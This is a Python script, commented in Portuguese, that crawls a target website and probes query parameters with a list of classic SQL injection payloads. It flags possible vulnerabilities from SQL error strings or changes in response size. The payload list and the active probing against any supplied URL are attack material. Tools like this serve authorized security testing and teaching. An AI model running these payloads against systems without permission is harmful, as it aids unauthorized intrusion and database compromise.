import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, urlencode
import sys

#biblioteca adicional, para o scanner pegar url direto da executação do script
import argparse


# configuração
TIMEOUT = 6
MAX_URLS = 100

# lista de payloads pra injeção SQL
PAYLOADS = [
    "'",
    "' OR '1'='1",
    "' OR 1=1--",
    "\" OR \"1\"=\"1",
    "' OR '1'='1'--",
    "' OR 1=1#",
    "admin'--",
    "' UNION SELECT NULL--",
    "1' AND '1'='1",
    "1' AND '1'='2"
]


def valida_url(url):
    p = urlparse(url)
    return bool(p.scheme and p.netloc)


def mesmo_dominio(url1, url2):
    return urlparse(url1).netloc == urlparse(url2).netloc


def crawl(url_inicial):
    """crawl básico do site"""
    
    fila = [url_inicial]
    visitados = set()
    urls_encontradas = []
    
    print(f"[*] Crawling {url_inicial}...")
    
    while fila and len(visitados) < MAX_URLS:
        url_atual = fila.pop(0)
        
        if url_atual in visitados:
            continue
        
        visitados.add(url_atual)
        
        try:
            r = requests.get(url_atual, timeout=TIMEOUT)
        except:
            continue
        
        urls_encontradas.append(url_atual)
        
        soup = BeautifulSoup(r.text, 'html.parser')
        
        for a in soup.find_all('a'):
            href = a.get('href')
            if not href:
                continue
            
            url_completa = urljoin(url_atual, href)
            
            if valida_url(url_completa) and mesmo_dominio(url_inicial, url_completa):
                if url_completa not in visitados and url_completa not in fila:
                    fila.append(url_completa)
    
    return urls_encontradas


def pega_parametros(url):
    """extrai params da query string"""
    parsed = urlparse(url)
    params = {}
    
    if parsed.query:
        for item in parsed.query.split('&'):
            if '=' in item:
                chave, valor = item.split('=', 1)
                params[chave] = valor
    
    return params


def testa_sql_injection(url):
    """
    Testa cada parâmetro com os payloads
    """
    params = pega_parametros(url)
    
    if not params:
        return []
    
    url_base = url.split('?')[0]
    
    # faz request normal pra comparar
    try:
        resp_base = requests.get(url, timeout=TIMEOUT)
        tamanho_base = len(resp_base.text)
    except:
        return []
    
    vulnerabilidades = []
    
    for nome_param in params:
        for payload in PAYLOADS:
            params_teste = params.copy()
            params_teste[nome_param] = payload
            
            url_teste = url_base + '?' + urlencode(params_teste)
            
            try:
                resp = requests.get(url_teste, timeout=TIMEOUT)
                
                # verifica diferença no tamanho da resposta
                diferenca = abs(len(resp.text) - tamanho_base)
                
                # procura por erros de SQL
                erros_sql = [
                    'sql syntax', 'mysql', 'mysqli_fetch', 
                    'unclosed quotation', 'syntax error',
                    'ORA-', 'PostgreSQL', 'SQLite', 'Warning'
                ]
                
                tem_erro = any(erro in resp.text for erro in erros_sql)
                
                # se mudou muito ou tem erro, provavelmente é vulnerável
                if diferenca > 80 or tem_erro:
                    vulnerabilidades.append({
                        'url': url_teste,
                        'parametro': nome_param,
                        'payload': payload,
                        'tamanho_diff': diferenca,
                        'tem_erro_sql': tem_erro
                    })
            except:
                pass
    
    return vulnerabilidades


if __name__ == '__main__':

    parser = argparse.ArgumentParser(description='SQL Injection Scanner')
    
    parser.add_argument('url', help='URL do alvo')
    parser.add_argument('-s', '--single', action='store_true', 
                       help='testa só a URL sem crawl')
    
    args = parser.parse_args()
    
    if not valida_url(args.url):
        print('[!] URL inválida')
        sys.exit(1)
    
    print('\n' + '='*70)
    print('SQL INJECTION SCANNER')
    print('='*70 + '\n')
    

    # pega URLs
    if args.single:
        urls = [args.url]
        print(f'[*] Modo single URL\n')
    else:
        urls = crawl(args.url)
        print(f'[*] {len(urls)} URLs coletadas\n')
    
    print('[*] Iniciando testes de SQL Injection...\n')
    

    total = 0
    
    for url in urls:
        vulns = testa_sql_injection(url)
        
        for v in vulns:
            total += 1
            print('[+] POSSÍVEL VULNERABILIDADE')
            print(f'    URL: {v["url"][:75]}...')
            print(f'    Param: {v["parametro"]}')
            print(f'    Payload: {v["payload"]}')
            print(f'    Diff tamanho: {v["tamanho_diff"]}')
            print(f'    Erro SQL: {v["tem_erro_sql"]}')
            print('-'*70)
    
    print(f'\n[*] Finalizado. Total: {total} possíveis vulnerabilidades\n')

